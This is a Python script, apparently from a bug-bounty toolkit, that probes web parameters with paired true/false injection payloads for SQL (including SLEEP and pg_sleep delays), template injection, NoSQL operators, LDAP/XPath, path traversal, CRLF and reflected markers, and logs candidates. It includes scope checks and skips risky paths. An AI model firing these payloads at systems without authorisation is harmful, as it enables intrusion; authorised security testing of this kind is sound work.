#!/usr/bin/env python3
"""Find injection candidates with harmless paired probes. Finds and confirms only: it never extracts data.

  inject.py targets/x/scope.txt -u 'https://h/p?id=7&q=a'          every GET parameter
  inject.py targets/x/scope.txt -u https://h/api --json '{"a":{"b":1}}' --write-ok
  inject.py targets/x/scope.txt --tsv targets/x/recon/params.tsv --max-rank 2 --limit 40
Options: -p name (one parameter)  -c sql,ssti (classes)  -H 'Name: v'  --data 'a=1&b=2'  --time (adds delay tests)

How it decides: several plain requests teach it what changes by itself. A probe that should change nothing
(true) must match them; its broken twin (false) must not. Two different pairs, each repeated, must agree.
Results: CANDIDATE, clean, blocked (WAF or rate limit: NOT clean; the line says which classes were refused and which were still tested), unstable (NOT clean), error (NOT clean).
Safety: GET only unless --write-ok; no OR, no stacked queries, no writes; skips login, delete, pay and similar paths.
"""
import argparse, collections, copy, html, json, pathlib, random, re, sys, time
from urllib.parse import parse_qsl, quote, urlencode, urlsplit, urlunsplit
import bb

RISKY = re.compile(r"log-?(in|out|off)|sign-?(in|out|up|off)|auth|reset|delete|remove|cancel|pay|checkout|purchase|transfer|send|subscribe|invite|confirm|approve|publish|password", re.I)
ERRORS = {
    "sql": r"SQL syntax.{0,40}(MySQL|MariaDB)|valid MySQL result|PG::SyntaxError|unterminated quoted string|syntax error at or near|ORA-\d{5}|SQLSTATE\[|Unclosed quotation mark|Incorrect syntax near|SQLite3?(::|\.)?\w*(Exception|Error)|unrecognized token: |ODBC .{0,30}Driver|quoted string not properly terminated",
    "ssti": r"jinja2\.exceptions|TemplateSyntaxError|Twig.{0,3}Error|freemarker\.(core|template)|org\.apache\.velocity|Smarty.{0,20}(Compiler|error)|ERB.{0,20}SyntaxError|SpelEvaluationException|ognl\.\w+Exception|mako\.exceptions|Liquid (syntax )?error",
    "nosql": r"MongoServerError|MongoError|CastError|BSONError|unknown (top level )?operator: \$|parsing_exception|query_shard_exception",
    "xpath": r"XPathException|Invalid XPath|xmlXPathEval|javax\.naming\.\w+Exception|Bad search filter",
}
# (label, true, false): {v} is the original value. true must behave like {v}; false must not.
PAIRS = {
    "sql": [
        ("string, single quote", [("{v}' AND '7'='7", "{v}' AND '7'='8"), ("{v}' AND 'ab' LIKE 'a%", "{v}' AND 'ab' LIKE 'b%")]),
        ("string, double quote", [('{v}" AND "7"="7', '{v}" AND "7"="8'), ('{v}" AND "ab" LIKE "a%', '{v}" AND "ab" LIKE "b%')]),
        ("LIKE '%value%'", [("{v}%' AND '7'='7' AND '%'='", "{v}%' AND '7'='8' AND '%'='"), ("{v}%' AND 3<4 AND '%'='", "{v}%' AND 4<3 AND '%'='")]),
        ("in brackets", [("{v}') AND ('7'='7", "{v}') AND ('7'='8"), ("{v}') AND ('ab' LIKE 'a%", "{v}') AND ('ab' LIKE 'b%")]),
        ("number", [("{v} AND 7=7", "{v} AND 7=8"), ("{v} AND 3<4", "{v} AND 4<3")]),
        ("no spaces, filter check", [("{v}'/**/AND/**/'7'/**/LIKE/**/'7", "{v}'/**/AND/**/'7'/**/LIKE/**/'8"), ("{v}'/**/AND/**/'ab'>'aa", "{v}'/**/AND/**/'aa'>'ab")]),
        ("ORDER BY", [("{v},(CASE WHEN 7=7 THEN 1 ELSE 1 END)", "{v},(CASE WHEN 7=7 THEN 1 ELSE)"), ("{v},(SELECT 1)", "{v},(SELECT 1")]),
    ],
    "ssti": [(f"{o}…{c} evaluates, output hidden", [(f"{{v}}{o}(3*4/2)*0{c}", f"{{v}}{o}3*)2(/4{c}"), (f"{{v}}{o}((7*8)/(2*4))*0{c}", f"{{v}}{o}7)(*)8)(2/(*4{c}")]) for o, c in (("{{", "}}"), ("${", "}"), ("<%=", "%>"), ("#{", "}"), ("{", "}"))],
    "xpath": [("LDAP filter", [("{v})(objectClass=*", "{v})(objectClass=zzq9"), ("{v})(cn=*", "{v})(cn=zzq9")])],
    "lfi": [("path is normalised", [("./{v}", "./zzq9/{v}"), ("zzq9/../{v}", "zzq9/zzq8/../{v}"), ])],
}
DELAY = [("MySQL string", "{v}' AND (SELECT 1 FROM (SELECT SLEEP({n}))x) AND '1'='1"), ("MySQL number", "{v} AND (SELECT 1 FROM (SELECT SLEEP({n}))x)"),
         ("PostgreSQL string", "{v}'||(SELECT CASE WHEN pg_sleep({n}) IS NULL THEN '' ELSE '' END)||'"), ("PostgreSQL number", "{v}+(SELECT CASE WHEN pg_sleep({n}) IS NULL THEN 0 ELSE 0 END)")]
SEV = {"sql": ("INJ-SQL", "P1"), "ssti": ("INJ-SSTI", "P1"), "nosql": ("INJ-NOSQL", "P2"), "orm": ("INJ-ORM", "P3"), "xpath": ("INJ-LDAP-XPATH", "P2"), "lfi": ("INJ-LFI", "P2"), "crlf": ("INJ-CRLF", "P3"), "reflect": ("CLI-XSS", "P4")}
CLASSES = list(SEV)


class Blocked(Exception):
    pass


class Unstable(Exception):
    pass


class Point:
    """One parameter of one request."""

    def __init__(self, t, url, name, value, form=None, body=None, path=None, headers=None):
        self.t, self.url, self.name, self.value, self.form, self.body, self.path = t, url, name, str(value), form, body, path
        self.headers, self.sent, self.took = dict(headers or {}), 0, 0.0

    def raw(self, value=None, rename=None, extra=None, obj=None):
        """Send with this value, a renamed parameter, one extra parameter, or a JSON object as the value."""
        value, name, h, data, url = self.value if value is None else value, rename or self.name, dict(self.headers), None, self.url

        def swap(pairs):
            out, done = [], False
            for k, v in pairs:
                if k == self.name and not done:
                    k, v, done = name, value, True
                out.append((k, v))
            return urlencode(out + ([extra] if extra else []), quote_via=quote)
        if self.body is not None:
            b = copy.deepcopy(self.body)
            cur = b
            for k in self.path[:-1]:
                cur = cur[k]
            cur[self.path[-1]] = obj if obj is not None else value
            data, h["Content-Type"] = json.dumps(b).encode(), "application/json"
        elif self.form is not None:
            data, h["Content-Type"] = swap(self.form).encode(), "application/x-www-form-urlencoded"
        else:
            u = urlsplit(self.url)
            url = urlunsplit((u.scheme, u.netloc, u.path, swap(parse_qsl(u.query, keep_blank_values=True)), ""))
        self.sent += 1
        t0 = time.monotonic()
        r = self.t.get(url, data=data, headers=h, limit=600_000)
        self.took = time.monotonic() - t0
        return r

    def ask(self, value=None, **kw):
        return self.sig(self.open(value, **kw), value)

    def open(self, value=None, **kw):
        """Like raw(), but a refused or lost probe is never mistaken for an answer."""
        r = self.raw(value, **kw)
        if r is None:
            raise Unstable("network error")
        if r[0] in (406, 429, 503) or (r[0] == 403 and self.base[0] != 403) or re.search(r"Attention Required! \| Cloudflare|Request Rejected|_Incapsula_|captcha-delivery", r[2][:5000]):
            raise Blocked(f"status {r[0]}")
        return r

    def sig(self, r, value):
        s = r[2]
        vs = {value or self.value, self.value} if len(self.value) > 2 or value else set()
        es = {e for v in vs for e in (v, html.escape(v), html.escape(v, quote=False), quote(v), quote(v, safe=""), json.dumps(v)[1:-1], v.replace("'", "&#39;").replace('"', "&#34;"))}
        for e in sorted(es, key=len, reverse=True):  # longest first, or the short original breaks up the probe
            s = s.replace(e, " ") if len(e) > 2 else s
        s = re.sub(r"[A-Za-z0-9+/_=-]{20,}|\d{5,}|\d\d:\d\d(:\d\d)?", " N ", s)
        return r[0], (r[1].get("Location") or "").split("?")[0], collections.Counter(re.findall(r"[^\s<>\"'=]+", s))

    @staticmethod
    def gap(a, b):
        return 10**6 if a[:2] != b[:2] else sum(((a[2] - b[2]) + (b[2] - a[2])).values())

    def learn(self):
        self.base = (0,)
        first = self.raw()  # first one warms caches, thrown away
        if first is None:
            raise Unstable("no answer")
        self.base = first
        rs = []
        for _ in range(4):
            r = self.raw()
            if r is None:
                raise Unstable("network error")
            if r[0] in (429, 503):
                raise Blocked(f"status {r[0]} without any probe")
            self.text = r[2]
            rs.append(self.sig(r, None))
        self.b0, self.noise = rs[0], max(self.gap(x, y) for x in rs for y in rs)
        if self.noise > 40:
            raise Unstable(f"page changes by itself ({self.noise} words)")

    def same(self, s):
        return self.gap(self.b0, s) <= self.noise

    def pair(self, yes, no, rounds=2):
        """yes(): like the plain request; no(): clearly unlike it. Every round must agree."""
        for _ in range(rounds):
            if not self.same(yes()) or self.gap(self.b0, no()) <= self.noise * 2:
                return False
        return True


def fill(s, p, **k):
    return s.replace("{v}", p.value).replace("{n}", str(k.get("n", "")))


def run(p, classes, delay):
    """Yield (class, how it was seen). p.learn() must have run."""
    for c in classes:
        got = None
        for label, pairs in PAIRS.get(c, []):
            if (c == "sql" and label == "number" and not re.fullmatch(r"-?\d+(\.\d+)?", p.value)) or (c in ("lfi", "xpath") and not p.value):
                continue
            if all(p.pair(lambda: p.ask(fill(y, p)), lambda: p.ask(fill(n, p))) for y, n in pairs):
                got = f"{label}: {fill(pairs[0][0], p)!r} behaves like the original, {fill(pairs[0][1], p)!r} does not; second pair agrees"
                break
        if c == "lfi" and got and p.pair(lambda: p.ask(p.value), lambda: p.ask("zzq9" + p.value)) is False:
            got = None
        if c == "ssti" and not got:
            for o, e in (("{{", "}}"), ("${", "}"), ("<%= ", " %>"), ("#{", "}"), ("@(", ")"), ("*{", "}"), ("{", "}")):
                hit = 0
                for _ in range(2):
                    a, b = random.randint(2000, 9000), random.randint(2000, 9000)
                    r = p.open(f"{p.value}{o}{a}*{b}{e}")
                    hit += bool(r and str(a * b) in r[2] and str(a * b) not in p.text)
                    if not hit:
                        break
                if hit == 2:
                    got = f"{o}{a}*{b}{e} came back as {a * b}, twice with different numbers"
                    break
        if c in ERRORS and not got:
            rx = re.compile(ERRORS[c], re.I | re.S)
            bad = {"sql": ("'", '"', "\\", "?\0", ":zzq9\0"), "ssti": ("${{<%[%'\"}}%\\.", "{{1/0}}", "${1/0}"), "nosql": ("'\"\\;{}",), "xpath": ("']", ")(")}[c]
            for x in bad:
                rs = [p.open(p.value + x) for _ in range(2)]
                m = [rx.search(r[2]) for r in rs if r]
                if len(m) == 2 and all(m) and not rx.search(p.text):
                    got = f"{x!r} gives the server error {m[0][0][:80]!r}, twice; the plain request does not. An error alone is a lead"
                    break
        if c == "nosql" and not got:
            if p.body is not None:
                def ob(op, v):
                    return lambda: p.ask(None, obj={op: v})
            else:
                def ob(op, v):
                    return lambda: p.ask(v, rename=f"{p.name}[{op}]")
            esc = re.escape(p.value)
            if p.value and p.pair(ob("$eq", p.value), ob("$eq", "zzq9")) and p.pair(ob("$regex", f"^{esc}$"), ob("$regex", "^zzq9$")):
                got = "$eq and $regex operators are obeyed"
        if c == "orm" and p.body is None and p.value:
            for y, n, z in (("__startswith", "__startswith", "__zzq"), ("__contains", "__contains", "__zzq"), ("[contains]", "[contains]", "[zzq]"), ("_cont", "_cont", "_zzq")):
                if p.pair(lambda: p.ask(p.value, rename=p.name + y), lambda: p.ask("zzq9", rename=p.name + n)) and not p.same(p.ask(p.value, rename=p.name + z)):
                    got = f"filter operator {p.name}{y} is obeyed and an unknown one is not. Next: try it on a hidden field of your own record"
                    break
        if c == "crlf":
            for x in ("\r\nX-Sectest: zzq9", "\nX-Sectest: zzq9", "\u560d\u560aX-Sectest: zzq9"):
                rs = [p.open(p.value + x) for _ in range(2)]
                if all(r and r[1].get("X-Sectest") == "zzq9" for r in rs):
                    got = f"{x!r} adds a response header"
                    break
        if c == "reflect":
            r = p.open(p.value + "zq9'\"<zq>")
            if r and "zq9'\"<zq>" in r[2] and "html" in (r[1].get("Content-Type") or "").lower():
                got = "quotes and angle brackets come back unescaped in HTML. Next: context, CSP and a real browser"
        if c == "sql" and not got and delay:
            p.raw()
            normal = max(p.took, 0.05)
            for label, x in DELAY:
                ts = []
                for n in (2, 0, 4, 0, 3):
                    p.raw(fill(x, p, n=n))
                    ts.append(p.took - normal)
                    if len(ts) == 1 and ts[0] < 1.6:
                        break
                if len(ts) == 5 and all(abs(a - n) < 0.8 for a, n in zip(ts, (2, 0, 4, 0, 3))):
                    got = f"{label}: delays of 2, 0, 4, 0, 3 s gave {', '.join(f'{x:.1f}' for x in ts)} s"
                    break
        if got:
            for _ in range(8):  # a page that fails at random can look like a hit: the plain request must still be steady
                if not p.same(p.ask()):
                    raise Unstable("the plain request also changes by itself")
            yield c, got


def leaves(o, path=()):
    if isinstance(o, (dict, list)):
        for k, v in (o.items() if isinstance(o, dict) else enumerate(o)):
            yield from leaves(v, path + (k,))
    elif isinstance(o, (str, int, float)) and not isinstance(o, bool):
        yield path, o


def main():
    a = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    a.add_argument("scope")
    a.add_argument("-u", "--url")
    a.add_argument("--tsv")
    a.add_argument("--data")
    a.add_argument("--json")
    a.add_argument("-p", "--param")
    a.add_argument("-H", "--header", action="append", default=[])
    a.add_argument("-c", "--classes", default=",".join(CLASSES))
    a.add_argument("--max-rank", type=int, default=2)
    a.add_argument("--limit", type=int, default=40)
    a.add_argument("--resume", help="only with --tsv: skip parameters inject.jsonl settled since this time, YYYY-MM-DD HH:MM:SS")
    a.add_argument("--time", action="store_true")
    a.add_argument("--write-ok", action="store_true")
    a = a.parse_args()
    if (a.data or a.json) and not a.write_ok:
        sys.exit("POST changes things: use your own test account and add --write-ok")
    if bad := set(a.classes.split(",")) - set(CLASSES):
        sys.exit(f"unknown class {bad}; choose from {CLASSES}")
    t, pts = bb.Target(a.scope), []
    h = dict(x.split(": ", 1) for x in a.header)
    if a.tsv:
        for l in list(open(a.tsv))[1:]:
            rank, _, method, name, _, _, url = l.rstrip("\n").split("\t")
            if int(rank) <= a.max_rank and method == "GET":
                pts += [Point(t, url, k, v, headers=h) for k, v in parse_qsl(urlsplit(url).query, keep_blank_values=True) if k == name][:1]
    elif a.json:
        b = json.loads(a.json)
        pts = [Point(t, a.url, ".".join(map(str, q)), v, body=b, path=q, headers=h) for q, v in leaves(b)]
    elif a.url:
        f = parse_qsl(a.data, keep_blank_values=True) if a.data else None
        pts = [Point(t, a.url, k, v, form=f, headers=h) for k, v in f or parse_qsl(urlsplit(a.url).query, keep_blank_values=True)]
    else:
        sys.exit(__doc__)
    pts = [p for p in pts if not a.param or p.name == a.param]
    log_f = pathlib.Path(a.scope).resolve().parent / "inject.jsonl"
    if a.resume and log_f.exists():
        old = {d["where"] for d in map(json.loads, open(log_f)) if d["time"] >= a.resume and d["state"].startswith(("clean", "CANDIDATE", "blocked", "skipped", "error"))}
        pts = [p for p in pts if f"{urlsplit(p.url).netloc}{urlsplit(p.url).path} [{p.name}]" not in old]
    if len(pts) > a.limit:
        print(f"NOTE: {len(pts) - a.limit} of {len(pts)} parameters are over --limit and were NOT tested")
    n = collections.Counter()
    with open(pathlib.Path(a.scope).resolve().parent / "inject.jsonl", "a") as log:
        for p in pts[:a.limit]:
            where, found = f"{urlsplit(p.url).netloc}{urlsplit(p.url).path} [{p.name}]", []; shut = {}
            if not t.ok(p.url):
                state, why = "out of scope", ""
            elif RISKY.search(urlsplit(p.url).path) and not a.write_ok:
                state, why = "skipped", "path looks like an action: do it by hand"
            else:
                state, why = "clean", ""
                try:
                    p.learn(); cl = a.classes.split(",")
                    for one in cl:
                        try:
                            for c, how in run(p, [one], a.time):
                                found.append((c, how))
                                t.finding(*SEV[c], where, how, "prove the 'valid only if' line of " + SEV[c][0], p.url)
                        except Blocked as e:  # a filter refused this kind of probe: leave that kind, go on only if the plain page is still served
                            shut[one] = str(e)
                            if "429" in str(e) or "503" in str(e): raise
                            time.sleep(1); p.ask()
                    if shut: state, why = "blocked", f"{' '.join(shut)} ({next(iter(shut.values()))}); " + (f"clean: {' '.join(c for c in cl if c not in shut and c not in [f[0] for f in found])}" if len(shut) < len(cl) else "nothing else tested")
                except Blocked as e:
                    state, why = "blocked", str(e)
                except Unstable as e:
                    state, why = "unstable", str(e)
                if state == "clean" and p.base[0] >= 400:
                    state, why = "error", f"the plain page itself answers {p.base[0]}: NOT clean, find working values first"
                elif state == "clean" and p.base[0] in (301, 302, 303, 307, 308):
                    why = f"only a redirect ({p.base[0]}) was compared"
                if found:
                    state = "CANDIDATE" + (f", then {state}" if state != "clean" else "")
            n[state] += 1
            print(f"{state:10} {where} {p.sent} requests {why} {' '.join(c for c, _ in found)}", flush=True)
            log.write(json.dumps({"time": time.strftime("%F %T"), "where": where, "state": state, "why": why, "blocked": sorted(shut), "classes": a.classes, "delay": a.time, "requests": p.sent, "found": found}) + "\n")
    print("total:", dict(n))
    t.ran(" ".join(SEV[c][0] for c in a.classes.split(",")), f"{min(len(pts), a.limit)} of {len(pts)} parameters: {dict(n)}", n["clean"] + n["CANDIDATE"])


if __name__ == "__main__":
    main()
